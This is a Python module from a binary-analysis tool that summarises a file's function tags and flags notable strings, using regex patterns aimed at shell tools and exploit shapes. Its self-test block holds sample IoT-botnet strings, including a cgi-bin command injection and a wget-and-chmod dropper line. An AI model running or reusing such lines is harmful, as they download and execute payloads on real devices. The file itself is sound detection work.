"""File Overview tab: what a file is made of, in one read-only call.

Counts the file's function tags (origin / severity mix, a few notable
functions) and picks its notable strings. Reads only; no Ghidra, no external
lookups.
"""

import json
import re
from collections import Counter

from flask import request

from bsimvis.app.services import string_service
from bsimvis.app.services.bin_sim_tags import (
    AXIS_ORIGIN,
    AXIS_SEVERITY,
    is_library_tag,
    tag_axis,
)
from bsimvis.app.services.redis_client import get_redis

SEVERITIES = ("none", "low", "medium", "high")
MAX_FUNCS = 20000  # ponytail: containers / giant files get no mix, add paging if needed
NOTABLE = 6

# What a string is, most telling first. Shape beats keywords: a SOAP request that
# happens to contain "wget" is an exploit payload, not a shell command.
SHELL = r"\b(wget|curl|tftp|ftpget|busybox|chmod|sh -c|nc |netcat)\b|\$\(|`|%3B|%24%28"
HTTP_REQ = re.compile(r"^(GET|POST|PUT|HEAD|M-SEARCH|NOTIFY) \S+ HTTP/1\.[01]", re.I)
PAYLOAD = re.compile(r"<\?xml|<soap|<soapenv|cgi-bin/\S*\?|\bHTTP/1\.[01]\r?\n?", re.I)
DROPPER = re.compile(
    r"\b(wget|curl|tftp|ftpget)\b.{0,200}(://|/tmp|\||;)|chmod [+0-7ux]", re.I
)
URL = re.compile(r"^[a-z][a-z0-9+.-]*://\S+$", re.I)
IP = re.compile(r"\d{1,3}(?:\.\d{1,3}){3}(?::\d{1,5})?")
TLDS = "com|net|org|info|biz|ru|cn|su|tk|top|xyz|cc|io|me|pw|in|ir|kr|jp|de|uk|us|ws|ml|ga|cf|gq|onion"
DOMAIN = re.compile(rf"^(?:[a-z0-9-]+\.)+(?:{TLDS})(?::\d{{1,5}})?(?:/\S*)?$", re.I)
REGISTRY = re.compile(r"^(HKEY_|HK[LCU]M?\\|SOFTWARE\\)", re.I)
CMD = re.compile(
    r"^(/bin/|/usr/s?bin/|sh |busybox|cat |echo |rm |kill|cd |ps |ls |ifconfig|iptables|cmd(\.exe)?\b|powershell)",
    re.I,
)
PATH = re.compile(r"^(?:/[\w.@+-]+){2,}/?$|^[A-Za-z]:\\\S*$")
# kinds, most telling first; also the order the card ranks them in
KINDS = ("exploit", "dropper", "url", "ip", "domain", "registry", "cmd", "ua", "path")

NOISE_IP = re.compile(r"\b(127\.0\.0\.\d+|0\.0\.0\.0|255\.255\.255\.255)\b")


def _origin_kind(tags):
    """library > bundle > original, the same priority the bin_sim split uses."""
    origin = [t for t in tags if tag_axis(t) == AXIS_ORIGIN]
    if any(is_library_tag(t) for t in origin):
        return "library"
    if any(t.startswith(("malware:", "origin:bundle:")) for t in origin):
        return "bundle"
    return "original"


def _severity(tags):
    best = None
    for t in tags:
        if tag_axis(t) != AXIS_SEVERITY:
            continue
        name = t.split(":", 1)[-1]
        if name in SEVERITIES and (
            best is None or SEVERITIES.index(name) > SEVERITIES.index(best)
        ):
            best = name
    return best or "none"


def _top(counter, n):
    return [{"tag": t, "n": c} for t, c in counter.most_common(n)]


def composition(r, collection, md5):
    ids = [
        i.decode() if isinstance(i, bytes) else i
        for i in r.smembers(f"{collection}:idx:file:functions:{md5}")
    ]
    if not ids or len(ids) > MAX_FUNCS:
        return None
    pipe = r.pipeline(transaction=False)
    for fid in ids:
        pipe.get(fid if fid.endswith(":meta") else f"{fid}:meta")
    origin = {"library": 0, "bundle": 0, "original": 0}
    severity = dict.fromkeys(SEVERITIES, 0)
    sources, behaviors, notable = Counter(), Counter(), []
    for fid, raw in zip(ids, pipe.execute()):
        if not raw:
            continue
        meta = json.loads(raw)
        tags = list(meta.get("tags") or []) + list(meta.get("user_tags") or [])
        kind = _origin_kind(tags)
        origin[kind] += 1
        sev = _severity(tags)
        severity[sev] += 1
        if kind != "original":
            for t in tags:
                if tag_axis(t) == AXIS_ORIGIN:
                    sources[t.split("#")[0]] += 1
                    break
        cats = {":".join(t.split(":")[:3]) for t in tags if t.startswith("category:")}
        behaviors.update(cats)
        if sev in ("high", "medium") or kind == "original":
            fid = fid.removesuffix(":meta")
            notable.append(
                (
                    SEVERITIES.index(sev) if sev in ("high", "medium") else -1,
                    kind != "library",
                    meta.get("bsim_features_count") or 0,
                    {
                        "function_id": fid,
                        "function_name": meta.get("function_name")
                        or fid.rsplit(":", 1)[-1],
                        "namespace": meta.get("namespace"),
                        "return_type": meta.get("return_type"),
                        "parameters": meta.get("parameters") or [],
                        "entrypoint_address": fid.rsplit(":", 1)[-1],
                        "file_md5": md5,
                        "collection": collection,
                        "bsim_features_count": meta.get("bsim_features_count") or 0,
                        "severity": sev,
                        "categories": sorted(cats)[:2],
                    },
                )
            )
    notable.sort(key=lambda x: x[:3], reverse=True)
    # No medium / high function: show the biggest code that is the file's own.
    by_severity = bool(notable) and notable[0][0] >= 0
    if by_severity:
        notable = [n for n in notable if n[0] >= 0]
    return {
        "total": sum(origin.values()),
        "origin": origin,
        "severity": severity,
        "sources": _top(sources, 6),
        "behaviors": _top(behaviors, 8),
        "notable": [n[3] for n in notable[:NOTABLE]],
        "notable_by": "severity" if by_severity else "size",
    }


def string_kind(value):
    v = " ".join(value.split())
    if (HTTP_REQ.match(v) or PAYLOAD.search(v)) and len(v) > 60:
        return "exploit"
    if DROPPER.search(v):
        return "dropper"
    if URL.match(v):
        return "url"
    if len(v) <= 30 and IP.fullmatch(v):
        return "ip"
    if DOMAIN.match(v):
        return "domain"
    if REGISTRY.match(v):
        return "registry"
    if len(v) <= 160 and CMD.match(v):
        return "cmd"
    if v.startswith("Mozilla/"):
        return "ua"
    if len(v) <= 120 and PATH.match(v):
        return "path"
    return None


def notable_strings(r, collection, md5):
    page = string_service.file_strings(
        r, collection, md5, min_length=6, sort_by="length", sort_order="desc", limit=0
    )
    out = []
    for s in page["strings"]:
        kind = string_kind(s["value"])
        if kind == "ip" and NOISE_IP.search(s["value"]):
            kind = None
        value = " ".join(s["value"].split())
        # A string a YARA rule hit is notable even with no recognisable shape.
        if kind or s.get("rules"):
            out.append(
                {"value": value[:140], "kind": kind or "rule", "addr": s["addr"]}
            )
    # most telling kind first, then one per kind so five urls do not hide the one ip
    rank = {k: i for i, k in enumerate(KINDS)}
    out.sort(key=lambda x: rank.get(x["kind"], len(KINDS)))
    seen = set()
    first = [s for s in out if not (s["kind"] in seen or seen.add(s["kind"]))]
    rest = [s for s in out if s not in first]
    return (first + rest)[:NOTABLE], len(out)


def get_file_overview(file_md5):
    collection = request.args.get("collection", "main")
    r = get_redis()
    if not r.exists(f"{collection}:file:{file_md5}:meta"):
        return {"error": "File not found"}, 404
    strings, strings_total = notable_strings(r, collection, file_md5)
    return {
        "composition": composition(r, collection, file_md5),
        "strings": strings,
        "strings_notable_total": strings_total,
    }


if __name__ == "__main__":
    k = string_kind
    assert (
        k(
            '<?xml version="1.0"?><SOAP:Envelope xmlns:SOAP="http://schemas.xmlsoap.org/soap/envelope/">'
        )
        == "exploit"
    )
    assert (
        k("/cgi-bin/urlrestart.cgi?ip=%3B$(wget -q http://%s/bot -O /tmp/.z)&url=")
        == "exploit"
    )
    assert (
        k(
            'POST /upnp/control/WANIPConn1 HTTP/1.0 Content-Type: text/xml; charset="utf-8"'
        )
        == "exploit"
    )
    assert k("wget http://1.2.3.4/bins.sh -O /tmp/x; chmod 777 /tmp/x") == "dropper"
    assert k("http://evil.example/x") == "url" and k("185.1.2.3:23") == "ip"
    assert k("update.example.ru") == "domain" and k("/var/run/x.pid") == "path"
    assert k("/bin/busybox ECCHI") == "cmd" and k("Mozilla/5.0 (X11)") == "ua"
    assert k("hello world, nothing here") is None and k("libc.so.6") is None
    print("ok")
